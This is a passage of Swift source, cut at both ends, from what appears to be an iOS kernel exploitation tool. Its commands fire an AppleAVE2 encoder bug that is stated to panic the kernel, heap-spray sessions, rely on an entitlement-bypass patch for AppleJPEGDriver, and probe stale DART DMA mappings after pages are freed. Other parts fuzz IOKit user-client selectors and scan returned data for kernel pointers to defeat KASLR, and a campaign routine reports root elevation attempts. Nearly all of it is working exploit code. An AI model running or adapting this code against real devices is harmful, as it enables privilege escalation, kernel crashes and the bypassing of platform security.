            try _ = mtl.fireRead(CoreHandle(tag: probeTag, snapshot: Data()))
            RaceTrace.trace("fireRead ok")
            mtl.flush()
            client = mtl
            lines.append("  fire path: metal-blit-agx — preflight OK (formation \(mtl.formationMode))")
        } else {
            let ave = AVEDmaClient()
            ave.formationMode = mode
            if mode == "poolflush" || mode == "pref" {
                ave.churnPasses = 16
            }
            try ave.preflight()
            client = ave
            lines.append("  fire path: videotoolbox-avedecode (RequireHardware) — preflight OK" +
                         (mode == "classic" ? "" : " + formation mode \(mode)"))
        }
        let t0 = Date()
        do {
            let core = ExploitCore(client: client)
            let (out, report) = try core.campaign(iterations: iterations, rounds: rounds)
            lines.append(contentsOf: out.map { "  " + $0 })
            if !client.formationLog.isEmpty {
                let groomSteps = client.formationLog.filter { !$0.hasPrefix("out=") && !$0.hasPrefix("tag-hits=") }
                let decodes = client.formationLog.filter { $0.hasPrefix("out=") }
                let same = decodes.filter { $0.contains("out==canaryBuf") }.count
                if let first = groomSteps.first {
                    lines.append("  formation[0]: \(first)")
                }
                let uniq = Set(groomSteps)
                if uniq.count <= 3 {
                    lines.append("  formation: \(uniq.sorted().joined(separator: " | "))")
                }
                lines.append("  formation totals: groom-observed \(groomSteps.count)/\(client.formationLog.count); " +
                             "readout \(decodes.count) (decode reused canary buffer \(same))")
            }
            if let ave = client as? AVEDmaClient, ave.tagTrials > 0 {
                lines.append("  reference-read probe: tag-hits \(ave.tagHitTotal) across \(ave.tagTrials) fire decodes" +
                             " (canary visible in P-frame output = device re-read the reference pages)")
            }
            if let mtl = client as? MTLBlitClient {
                let pageCount = max(mtl.bufferLen / Core.pageSize, 1)
                lines.append("  §4D wide readback: \(mtl.structuredPageTotal) structured page(s) " +
                             "total; peak \(mtl.bestStructuredPages)/\(pageCount) in one trial")
                lines.append("     " + (mtl.pageTrialLog.last ?? "no per-page data"))
                if !mtl.observedPaSample.isEmpty {
                    lines.append("     PA leak sample: " +
                                 mtl.observedPaSample.prefix(4).joined(separator: " "))
                }
            }
            for extra in RaceVerboseLog.supplement(client: client, report: report, started: t0) {
                lines.append("  \(extra)")
            }
            // Fire hit/root callbacks so the UI lights up.
            let raceHits = (report["results"] as? [String: [String: Any]] ?? [:])
                .values.compactMap { $0["hits"] as? Int }.reduce(0, +)
            if raceHits > 0, let cb = onHit {
                DispatchQueue.main.async { cb(raceHits) }
            }
            if let ea = report["elevation_attempts"] as? [[String: Any]],
               ea.contains(where: { ($0["elevated"] as? Bool) == true }),
               let cb = onRoot {
                DispatchQueue.main.async { cb() }
            }
        } catch let e as CoreError {
            lines.append("  core failed: \(e.message)")
        } catch {
            lines.append("  core failed: \(error)")
        }
        } catch {
            RaceTrace.trace("race preflight failed: \(error)")
            return lines.joined(separator: "\n") +
                "\n  REFUSED: real DMA preflight failed — \(error)\n" +
                "  (no stub AppDmaClient fallback; fix client or mode)\n"
        }
        return lines.joined(separator: "\n") + "\n"
    }

    // ave probe              — N=16463 boundary check (non-destructive)
    // ave fire N             — fire with N layers (N >= 16464 panics) [operator go-ahead]
    // ave fire N encode      — fire after encoding one frame (pools live → partial-ptr path)
    // ave spray [COUNT] [N]  — heap-spray COUNT sessions then fire with N
    private func cmdAVE(args: [String]) -> String {
        let writer = AVEKernelWriter()
        let sub = args.first ?? "probe"
        var lines: [String] = []

        switch sub {
        case "probe":
            let (clean, prepOK, log) = writer.probe()
            lines = log
            let measured = log.contains { $0.contains("teardown returned cleanly") }
            lines.append(clean && prepOK && measured
                ? "ave probe: CONFIRMED — AppleAVE2 913.43.1 boundary holds [O]"
                : measured
                    ? "ave probe: unexpected result (clean=\(clean) prepOK=\(prepOK))"
                    : "ave probe: NOT CONFIRMED — requested N was not retained")

        case "dpb", "matrix":
            lines = writer.dpbPropertyMatrix()

        case "extprops", "external":
            lines = writer.externalPropertySurface()

        case "usage":
            lines = writer.dpbEncoderUsageSweep()

        case "public":
            lines = writer.dpbPublicMatrix()

        case "ntl":
            lines = writer.ntlSafeLadder()

        case "ntl-exact":
            lines = writer.ntlExactSetterReadback()

        case "hevc-props":
            lines = writer.hevcStructureProperties()

        case "hevc":
            lines = AVEHEVCProbe(log: { _ in }).run()

        case "avc":
            lines = writer.avcEncoderSurface()

        case "fire":
            let n = args.count > 1 ? (Int64(args[1]) ?? 16463) : 16463
            let encode = args.count > 2 && args[2] == "encode"
            lines.append("ave fire: N=\(n) encode=\(encode)")
            if n >= 16464 {
                lines.append("⚠️  N >= 16464 — WILL KERNEL PANIC if bug present on this build")
                lines.append("    firing under operator go-ahead...")
            }
            lines.append(contentsOf: writer.fire(n: n, encode: encode))

        case "blind":
            let n = args.count > 1 ? (Int64(args[1]) ?? 16463) : 16463
            let encode = args.count > 2 && args[2] == "encode"
            lines.append("ave blind: N=\(n) encode=\(encode)")
            lines.append(contentsOf: writer.fireSetterOnly(n: n, encode: encode))

        case "spray":
            let count = args.count > 1 ? (Int(args[1]) ?? 32) : 32
            let n     = args.count > 2 ? (Int64(args[2]) ?? 16463) : 16463
            lines.append("ave spray: count=\(count) N=\(n)")
            lines.append(contentsOf: writer.sprayFire(sprayCount: count, n: n))

        default:
            lines = [
                "usage:",
                "  ave probe              — N=16463 boundary check (non-destructive)",
                "  ave fire N [encode]    — fire with N temporal layers (N >= 16464 PANICS)",
                "  ave blind N [encode]   — one setter-only threshold attempt",
                "  ave spray [COUNT] [N]  — heap-spray COUNT sessions then fire",
                "  ave ntl                — safe external-repo-compatible NTL ladder",
                "  ave ntl-exact          — exact bridged-Int setter plus CopyProperty readback",
                "  ave hevc-props         — bounded HEVC scalar/array property reachability",
                "  ave hevc               — bounded HEVC parameter-set reachability probe",
                "  ave avc                — bounded hardware H.264 encoder reachability probe",
                "  ave public             — public AVE property matrix + one encode",
                "  ave extprops           — extended external-repo AVE property/spec probe",
            ]
        }
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - jpeg command (requires stage C JPEG entitlement bypass patch)
    // Runs probe -mjpeg to verify s8/s9 poweron selectors now succeed, then
    // attempts a real startEncoder submission with a canary-tagged 88-byte struct.
    //
    // Before stage C patch: s8 → 0xe00002bc kIOReturnError (poweron bool=0)
    // After  stage C patch: s8 → success or 0xe00002cc (gate busy = session open needed)
    private func cmdJPEG(args: [String]) -> String {
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "jpeg: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet   = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen  = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask  = dlsym(kit, "mach_task_self_"),
              let fSM    = dlsym(kit, "IOConnectCallStructMethod") else {
            return "jpeg: dlsym IOKit symbols missing\n"
        }
        let ioMatch  = unsafeBitCast(fMatch, to: (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet    = unsafeBitCast(fGet,   to: (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen   = unsafeBitCast(fOpen,  to: (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose  = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task     = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias SMFn = @convention(c) (UInt32, UInt32, UnsafeRawPointer?, Int, UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32
        let structM  = unsafeBitCast(fSM,    to: SMFn.self)
        guard let dict = ioMatch("AppleJPEGDriver") else { return "jpeg: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict)
        guard svc != 0 else { return "jpeg: AppleJPEGDriver not found\n" }
        var conn: UInt32 = 0
        let ko = ioOpen(svc, task, 0, &conn)
        var lines = [String(format: "jpeg: IOServiceOpen(t=0) kr=0x%08x conn=0x%x", UInt32(bitPattern: ko), conn)]
        guard ko == 0 && conn != 0 else { return lines.joined(separator: "\n") + "\n" }
        defer { _ = ioClose(conn) }

        // s8: 4-byte poweron — gated on entitlement bool [uc+0x108]
        // Before patch → 0xe00002bc; after patch → 0xe00002cc or 0x0
        var pow: UInt32 = 1
        let ks8 = withUnsafeBytes(of: &pow) { p -> Int32 in structM(conn, 8, p.baseAddress!, 4, nil, nil) }
        lines.append(String(format: "jpeg: s8 poweron(1)  → 0x%08x", UInt32(bitPattern: ks8)))

        // s9: no-args, also ent-gated
        var oSz: Int = 0
        let ks9 = structM(conn, 9, nil, 0, nil, &oSz)
        lines.append(String(format: "jpeg: s9 ()          → 0x%08x", UInt32(bitPattern: ks9)))

        // s0: no-args, no ent gate — reference baseline
        oSz = 0
        let ks0 = structM(conn, 0, nil, 0, nil, &oSz)
        lines.append(String(format: "jpeg: s0 ()          → 0x%08x (no ent gate, baseline)", UInt32(bitPattern: ks0)))

        // s1/s3 (startEncoder, 88/88) with canary header
        let canaryBytes: [UInt8] = [UInt8](Core.canaryPrefix) + [0x4A, 0x50, 0x47, 0x00]
        var inBuf  = [UInt8](repeating: 0, count: 88)
        var outBuf = [UInt8](repeating: 0, count: 88)
        inBuf.replaceSubrange(0..<min(canaryBytes.count, 88), with: canaryBytes)
        for sel: UInt32 in [1, 3] {
            var sz = 88
            let kr = structM(conn, sel, inBuf, 88, &outBuf, &sz)
            let outHit = !outBuf.prefix(canaryBytes.count).elementsEqual(canaryBytes)
                      && outBuf.contains(where: { canaryBytes.contains($0) })
            lines.append(String(format: "jpeg: s%u (88/88)    → 0x%08x canaryInOut=%d", sel, UInt32(bitPattern: kr), outHit ? 1 : 0))
        }
        lines.append("jpeg: 0xe00002bc kIOReturnError (ent-gate bit clear / delegate NULL), " +
                     "0xe00002cc CannotLock, 0xe00002c1 NotPrivileged")
        lines.append("jpeg: kIOReturnNotOpen is 0xe00002cd — 0x2bc is NOT that; it is the " +
                     "thunk's delegate/gate rejection")
        lines.append("jpeg: s8→0xe00002bc means the ent patch is NOT applied; " +
                     "s8→CannotLock/success means the gate action was reached")
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - bgrace command (backgrounding purgeable-reclaim path, §4B(a))
    // Tests whether iOS reclaims purgeable anonymous pages under memory pressure
    // while a DART mapping survives (Variant W window in 27.0.1).
    //
    // NOTE: a synchronous DMA client's IOKit::prepare() re-faults the pages it
    // is handed at submission time, so this probe only observes a stale DART
    // mapping when the driver *kept* the translation across the reclaim — which
    // is exactly what the s1-acquire step below (added 2026-10-28) sets up, and
    // it is why the reclaim now happens AFTER the mapping is taken. Without the
    // acquire step every run reclaimed a page the device had never been shown,
    // so `staleHits` could never be nonzero by construction. For full
    // attribution (baseline content class, re-prepared vs stale classification,
    // per-trial codes) use `jrace` instead.
    private func cmdBGRace(args: [String]) -> String {
        let iters = Int(args.first ?? "4") ?? 4
        let pressureMB = 256
        var lines = ["bgrace: §4B(a) DONTNEED-reclaim + stale-DART probe — \(iters) iter(s)"]

        // IOKit plumbing (same pattern as cmdProbe)
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "bgrace: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet   = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen  = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask  = dlsym(kit, "mach_task_self_"),
              let fSM    = dlsym(kit, "IOConnectCallStructMethod") else {
            return "bgrace: dlsym IOKit symbols missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to: (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet   = unsafeBitCast(fGet,   to: (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen  = unsafeBitCast(fOpen,  to: (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task    = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias SMFn = @convention(c) (UInt32, UInt32, UnsafeRawPointer?, Int, UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32
        let structM = unsafeBitCast(fSM,    to: SMFn.self)

        // Open JPEG client (entitlement bypass from stage C)
        var jpegConn: UInt32 = 0
        var jpegLive = false
        if let dict = ioMatch("AppleJPEGDriver") {
            let svc = ioGet(0, dict)
            if svc != 0 {
                if ioOpen(svc, task, 0, &jpegConn) == 0 && jpegConn != 0 {
                    var pow: UInt32 = 1
                    let ks8 = withUnsafeBytes(of: &pow) { p -> Int32 in
                        structM(jpegConn, 8, p.baseAddress!, 4, nil, nil)
                    }
                    jpegLive = UInt32(bitPattern: ks8) != 0xe00002bc
                    lines.append(String(format: "bgrace: JPEG open, s8=0x%08x jpegLive=%d",
                                        UInt32(bitPattern: ks8), jpegLive ? 1 : 0))
                }
            }
        }
        if !jpegLive { lines.append("bgrace: JPEG not live — run stage C first, then bgrace") }

        // MADV_DONTNEED (4): returns PAs to free list immediately; CPU VA stays valid
        // (reads zero on next access). DART mapping is unaffected by the CPU-side reclaim
        // — that is the Variant W stale window we are probing.
        // MADV_FREE_REUSABLE (7) was the prior value: it is a lazy purgeable marker that
        // does NOT immediately free pages (cpuIntact always true → no stale observation).
        let MADV_DONTNEED: Int32 = 4
        var reclaimObserved = 0
        var staleHits = 0
        let pageSize = Int(vm_page_size)
        let pressureBytes = pressureMB * 1024 * 1024

        for iter in 0..<iters {
            // 1. Allocate one anonymous page, fill with canary
            guard let base = mmap(nil, pageSize, PROT_READ | PROT_WRITE,
                                  MAP_ANON | MAP_PRIVATE, -1, 0),
                  base != MAP_FAILED else {
                lines.append("bgrace[\(iter)]: mmap failed errno=\(errno)"); continue
            }
            defer { munmap(base, pageSize) }
            var canaryBytes = [UInt8](Core.canaryPrefix)
            canaryBytes += [UInt8(iter & 0xFF), 0x42, 0x47, 0x52]
            base.assumingMemoryBound(to: UInt8.self)
                .withMemoryRebound(to: UInt8.self, capacity: canaryBytes.count) { p in
                for (i, b) in canaryBytes.enumerated() { p[i] = b }
            }

            // 1b. §4A MAPPING ACQUISITION — the step this command was missing.
            //     The device only ever maps a frame it is *shown*: reclaiming a
            //     page the driver has never seen cannot leave a stale mapping
            //     behind, which is why every earlier DONTNEED-first run could
            //     not observe one. Submit ONCE with the canary page INTACT so
            //     the driver takes the translation, then reclaim underneath it.
            var acquire: UInt32 = 0
            if jpegLive && jpegConn != 0 {
                let st = JPEGUserClient.encodeStruct(
                    width: 128, height: 128, encodeMode: 2,
                    srcPtr: UInt64(UInt(bitPattern: base)),
                    dstPtr: UInt64(UInt(bitPattern: base)),
                    size: UInt32(pageSize))
                let inB = st
                var outB = [UInt8](repeating: 0, count: 88)
                var oSz = 88
                let kr = inB.withUnsafeBytes { si -> Int32 in
                    outB.withUnsafeMutableBytes { so -> Int32 in
                        structM(jpegConn, 1, si.baseAddress!, 88, so.baseAddress!, &oSz)
                    }
                }
                acquire = UInt32(bitPattern: kr)
                lines.append(String(format: "bgrace[%d]: §4A s1 acquire → %@",
                                    iter, JPEGUserClient.describe(acquire)))
            }

            // 2. DONTNEED: immediately returns PAs to free list
            let mrc = Darwin.madvise(base, pageSize, MADV_DONTNEED)
            lines.append("bgrace[\(iter)]: madvise(DONTNEED) rc=\(mrc)")

            // 3. PT-churn: drive page-table allocation so freed PAs can be retyped as
            //    kernel PT pages (raises chance of the SPTM retype crossing the DART window)
            var churnArenas = [(UnsafeMutableRawPointer, Int)]()
            for _ in 0..<256 {
                if let p = mmap(nil, pageSize, PROT_READ|PROT_WRITE,
                                MAP_ANON|MAP_PRIVATE, -1, 0), p != MAP_FAILED {
                    p.storeBytes(of: UInt8(0), toByteOffset: 0, as: UInt8.self)
                    churnArenas.append((p, pageSize))
                }
            }
            for (p, len) in churnArenas { munmap(p, len) }

            // 4. Pressure to encourage XNU VM compaction
            if let p = malloc(pressureBytes) {
                for off in stride(from: 0, to: pressureBytes, by: pageSize) {
                    p.storeBytes(of: UInt8(0xAA), toByteOffset: off, as: UInt8.self)
                }
                Thread.sleep(forTimeInterval: 0.5)
                free(p)
            }

            // 5. Check canary: DONTNEED zeroes the page from CPU perspective
            let readBack = base.load(as: UInt32.self)
            let expected = UInt32(canaryBytes[0]) | (UInt32(canaryBytes[1]) << 8)
                         | (UInt32(canaryBytes[2]) << 16) | (UInt32(canaryBytes[3]) << 24)
            let cpuIntact = readBack == expected
            if !cpuIntact { reclaimObserved += 1 }
            lines.append(String(format: "bgrace[%d]: cpu 0x%08x %@ (want 0x%08x)",
                iter, readBack, cpuIntact ? "INTACT" : "WIPED", expected))

            // 6. JPEG DMA on the (possibly reclaimed) VA — stale-mapping probe
            //
            //    s1 struct layout (AppleJPEGDriverIOStruct, 88 bytes [O]):
            //      +0x14  u32   width
            //      +0x18  u16   height
            //      +0x2c  u32   encode_mode (2 = simplest branch in handler)
            //      +0x30  u64   ptr_30 — input buffer VA (DART DMA source)
            //      +0x48  u32   size
            //
            //    Stale-hit signal: CPU sees page wiped (!cpuIntact) but JPEG DMA
            //    succeeds (kr==0) — DART mapping survived the CPU reclaim.
            if jpegLive && jpegConn != 0 {
                var inBuf  = [UInt8](repeating: 0, count: 88)
                var outBuf = [UInt8](repeating: 0, count: 88)
                let srcPtr = UInt64(UInt(bitPattern: base))
                // width
                var w14: UInt32 = 128
                withUnsafeBytes(of: w14) { inBuf.replaceSubrange(0x14..<0x18, with: $0) }
                // height
                var h18: UInt16 = 128
                withUnsafeBytes(of: h18) { inBuf.replaceSubrange(0x18..<0x1a, with: $0) }
                // encode_mode = 2
                var em: UInt32 = 2
                withUnsafeBytes(of: em) { inBuf.replaceSubrange(0x2c..<0x30, with: $0) }
                // input buffer VA at +0x30 (DART source)
                withUnsafeBytes(of: srcPtr) { inBuf.replaceSubrange(0x30..<0x38, with: $0) }
                // buffer size
                var sz48: UInt32 = UInt32(pageSize)
                withUnsafeBytes(of: sz48) { inBuf.replaceSubrange(0x48..<0x4c, with: $0) }
                var sz = 88
                let kr = structM(jpegConn, 1, inBuf, 88, &outBuf, &sz)
                // Stale: CPU wiped the page but DMA succeeded → DART mapping survived
                let staleMapLive = !cpuIntact && (kr == 0)
                if staleMapLive { staleHits += 1 }
                lines.append(String(format: "bgrace[%d]: s1→0x%08x cpuWiped=%d dmaSuc=%d%@",
                    iter, UInt32(bitPattern: kr), cpuIntact ? 0 : 1, kr==0 ? 1 : 0,
                    staleMapLive ? " *** STALE MAP LIVE ***" : ""))
            }
        }
        if jpegConn != 0 { _ = ioClose(jpegConn) }
        lines.append(String(format: "bgrace: reclaimObserved=%d/%d staleHits=%d",
                            reclaimObserved, iters, staleHits))
        lines.append("bgrace: MEASURED (madvprobe, 2026-10-28) — MADV_DONTNEED, FREE,")
        lines.append("        FREE_REUSABLE(+REUSE) and PAGEOUT leave contents INTACT on this")
        lines.append("        build; they return NO frame. So reclaimObserved==0 is a property")
        lines.append("        of the primitive, NOT evidence about the driver, and this command")
        lines.append("        can no longer form the §4B condition by construction.")
        lines.append("bgrace: the releasing primitive is munmap — use `jrace` " +
                     "(default mode unmap) for the map→release→fire ordering")
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - ioscall command (IOSurfaceRootUserClient selector harness)
    //
    // Why this exists. The IOSurface 27.2 fix adds a not-ready gate to a keyed
    // list lookup. That lookup is reachable from *selector 5* of
    // IOSurfaceRootUserClient, whose 9-instruction trampoline shows the shape:
    //
    //   ldr x1, [args, #0x10]     ; must be non-null else kIOReturnBadArgument
    //   mov x3, x0                ; the client
    //   ldr x2, [args, #0x30]     ; the 24-byte input struct
    //   ldr x0, [x0,     #0xe8]   ; the container the lookup runs on
    //   b   <lookup-or-insert>
    //
    // and the lookup keys on input_struct+8 paired with the client pointer.
    // So: key at +8 of the struct, and the non-null field at args+0x10 — which
    // is exactly what an ASYNC call supplies and a synchronous one does not.
    //
    // This command calls the selector for real and reports what comes back.
    // Nothing here writes to kernel memory; the worst expected outcome of a
    // malformed argument is an error return or a panic on a dev unit.
    /// kIOUCVariableStructureSize — table declares -1; pick a bounded probe size.
    private func iosResolvedStructIn(_ declared: Int, sel: Int) -> Int {
        if declared >= 0 { return declared }
        if sel == 19 { return 24 }
        return 24
    }

    private func iosResolvedStructOut(_ declared: Int) -> Int {
        if declared >= 0 { return declared }
        return 256
    }

    private func cmdIOSCall(args: [String]) -> String {
        var callArgs = args
        let usePin = callArgs.contains("pin")
        if usePin { callArgs.removeAll { $0 == "pin" } }
        let sel = UInt32(callArgs.first.flatMap { Int($0) } ?? 5)
        // Only an explicit "async" token selects the async path; every other
        // argument is a key=value setting, so positional guessing breaks.
        var mode = callArgs.contains("async") ? "async" : "sync"
        if usePin, Int(sel) < IOSurfaceRootTableA.rows.count {
            let row = IOSurfaceRootTableA.rows[Int(sel)]
            mode = row.async ? "async" : "sync"
        }
        // Target service, so this works as a general user-client selector
        // fuzzer rather than an IOSurface-only tool: every method reachable
        // from a sandboxed app is attack surface, and `svc=NAME` is how we find
        // out which ones actually answer.
        var service = "IOSurfaceRoot"
        for a in callArgs where a.hasPrefix("svc=") {
            service = String(a.dropFirst(4))
        }
        var openType: UInt32 = 0
        for a in callArgs where a.hasPrefix("type=") {
            openType = UInt32(a.dropFirst(5)) ?? 0
        }
        func hex(_ s: String) -> UInt64 {
            UInt64(s.hasPrefix("0x") ? String(s.dropFirst(2)) : s, radix: 16) ?? 0
        }
        var w0: UInt64 = callArgs.count > 2 ? hex(callArgs[2]) : 0
        var w1: UInt64 = callArgs.count > 3 ? hex(callArgs[3]) : 0
        var w2: UInt64 = callArgs.count > 4 ? hex(callArgs[4]) : 0
        // Key=value form for the struct payload (positional args collide with
        // the key=value settings, so `w0=…` is the reliable spelling).
        for a in callArgs {
            if a.hasPrefix("w0=") { w0 = hex(String(a.dropFirst(3))) }
            if a.hasPrefix("w1=") { w1 = hex(String(a.dropFirst(3))) }
            if a.hasPrefix("w2=") { w2 = hex(String(a.dropFirst(3))) }
        }

        var lines = [String(format: "ioscall: svc=%@ sel=%u mode=%@%@ type=%u w0=%#llx w1=%#llx w2=%#llx",
                            service, sel, mode, usePin ? " (table-A pin)" : "", openType, w0, w1, w2)]

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "ioscall: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fSM = dlsym(kit, "IOConnectCallStructMethod") else {
            return "ioscall: dlsym IOKit symbols missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias SMFn = @convention(c) (UInt32, UInt32, UnsafeRawPointer?, Int,
                                         UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32
        let syncCall = unsafeBitCast(fSM, to: SMFn.self)

        guard let dict = ioMatch(service) else {
            return lines.joined(separator: "\n") + "\n  IOServiceMatching(\(service)) failed\n"
        }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        guard svc != 0 else {
            return lines.joined(separator: "\n") + "\n  \(service) not found\n"
        }
        var conn: UInt32 = 0
        let ko = ioOpen(svc, task, openType, &conn)
        lines.append(String(format: "  IOServiceOpen kr=0x%08x conn=0x%x",
                            UInt32(bitPattern: ko), conn))
        guard ko == 0, conn != 0 else {
            return lines.joined(separator: "\n") + "\n"
        }
        defer { _ = ioClose(conn) }

        // Shape parameters. The candidate dispatch tables in this kext give
        // (scalarIn, structIn, scalarOut, structOut) per selector. The sweep
        // fires those shapes at the live client to find which table is the real
        // one — a question no static test in this toolchain can answer, because
        // cross-kext pointers are zero-on-disk import binds.
        func num(_ key: String, _ def: Int) -> Int {
            for a in callArgs where a.hasPrefix(key + "=") {
                return Int(a.dropFirst(key.count + 1)) ?? def
            }
            return def
        }
        var si = max(num("si", 0), 0), st = max(num("st", 24), 0)
        var so = max(num("so", 0), 0), sto = max(num("sto", 0), 0)
        if usePin, Int(sel) < IOSurfaceRootTableA.rows.count {
            let row = IOSurfaceRootTableA.rows[Int(sel)]
            si = row.si
            st = iosResolvedStructIn(row.st, sel: Int(sel))
            so = row.so
            sto = iosResolvedStructOut(row.sto)
        }
        lines.append("  shape scalarIn=\(si) structIn=\(st) scalarOut=\(so) structOut=\(sto)")

        var input = [UInt64](repeating: 0, count: max(si, 1))
        // Scalar input values. Zero-only scalars mean a method that dispatches on
        // its first argument can only ever be probed in its "0" branch, which is
        // how most IOKit selectors distinguish operations (e.g. an index or a
        // command code). s0..s3 set them individually.
        for i in 0..<4 {
            for a in callArgs where a.hasPrefix("s\(i)=") {
                let v = hex(String(a.dropFirst(3)))
                if i < input.count { input[i] = v }
            }
        }
        var structIn = [UInt8](repeating: 0, count: max(st, 1))
        var w = [w0, w1, w2]
        for i in 0..<3 where structIn.count >= (i + 1) * 8 {
            withUnsafeBytes(of: &w[i]) { structIn.replaceSubrange(i * 8..<(i + 1) * 8, with: $0) }
        }
        var output = [UInt64](repeating: 0, count: max(so, 1))
        var structOut = [UInt8](repeating: 0, count: max(sto, 1))
        // IOConnectCallMethod takes uint32_t* for the scalar count and size_t*
        // for the struct count — not the same integer width.
        var soCnt = UInt32(so)
        var stoCnt = sto

        guard let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return lines.joined(separator: "\n") + "\n  IOConnectCallMethod missing\n"
        }
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let genericCall = unsafeBitCast(fCM, to: CMFn.self)

        if mode == "async", let fAM = dlsym(kit, "IOConnectCallAsyncMethod") {
            typealias AMFn = @convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt64>?,
                                             UInt32, UnsafePointer<UInt64>?, UInt32,
                                             UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                             UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                             UnsafeMutablePointer<Int>?) -> Int32
            let asyncCall = unsafeBitCast(fAM, to: AMFn.self)
            var wake: UInt32 = 0
            _ = mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &wake)
            let refVal: UInt64 = callArgs.count > 5 ? hex(callArgs[5]) : 1
            var refs: [UInt64] = [refVal]
            let kr = structIn.withUnsafeBytes { src -> Int32 in
                structOut.withUnsafeMutableBytes { dst -> Int32 in
                    asyncCall(conn, sel, wake, &refs, 1, input, UInt32(si),
                              src.baseAddress!, st, &output, &soCnt,
                              dst.baseAddress!, &stoCnt)
                }
            }
            lines.append(String(format: "  ASYNC sel %u -> 0x%08x", sel, UInt32(bitPattern: kr)))
            if soCnt > 0 {
                lines.append("  SCALAR_OUT[\(soCnt)/\(output.count)] " + output.prefix(Int(soCnt)).map { String(format: "%#llx", $0) }.joined(separator: " "))
            }
        } else {
            let kr = structIn.withUnsafeBytes { src -> Int32 in
                structOut.withUnsafeMutableBytes { dst -> Int32 in
                    genericCall(conn, sel, input, UInt32(si), src.baseAddress!, st,
                                &output, &soCnt, dst.baseAddress!, &stoCnt)
                }
            }
            lines.append(String(format: "  SYNC  sel %u -> 0x%08x", sel, UInt32(bitPattern: kr)))
            if soCnt > 0 {
                lines.append("  SCALAR_OUT[\(soCnt)/\(output.count)] " + output.prefix(Int(soCnt)).map { String(format: "%#llx", $0) }.joined(separator: " "))
            }
        }
        // `hex` dumps the returned struct bytes and flags qwords that look like
        // kernel pointers (0xffff…). A selector that copies an internal kernel
        // struct to userspace and is not fully overwritten by the caller is an
        // info-leak candidate (KASLR defeat), which is the read half of a kernel
        // read/write primitive.
        if callArgs.contains("hex") {
            let n = min(structOut.count, Int(stoCnt))
            var hexline = ""
            for i in 0..<n { hexline += String(format: "%02x", structOut[i]) }
            lines.append("  OUT[\(stoCnt)/\(structOut.count)] \(hexline)")
            var ptrs: [String] = []
            var k = 0
            while k + 8 <= structOut.count {
                let q = structOut.withUnsafeBytes { $0.loadUnaligned(fromByteOffset: k, as: UInt64.self) }
                if (q & 0xffff000000000000) == 0xffff000000000000 {
                    ptrs.append(String(format: "+0x%03x=%#llx", k, q))
                }
                k += 8
            }
            lines.append("  KPTR \(ptrs.count): \(ptrs.prefix(32).joined(separator: " "))")
        }
        lines.append("  0x0=success  0xe00002c2=BadArgument  0xe00002c7=Unsupported  0xe00002bc=Error/NotOpen")
        return lines.joined(separator: "\n") + "\n"
    }

    /// Bounded kernel-pointer output scan over the known 24A446 IOSurfaceRoot
    /// dispatch table. This is a leak-discovery arm only: it never dereferences
    /// a returned value and never treats a kernel-shaped qword as proof of a
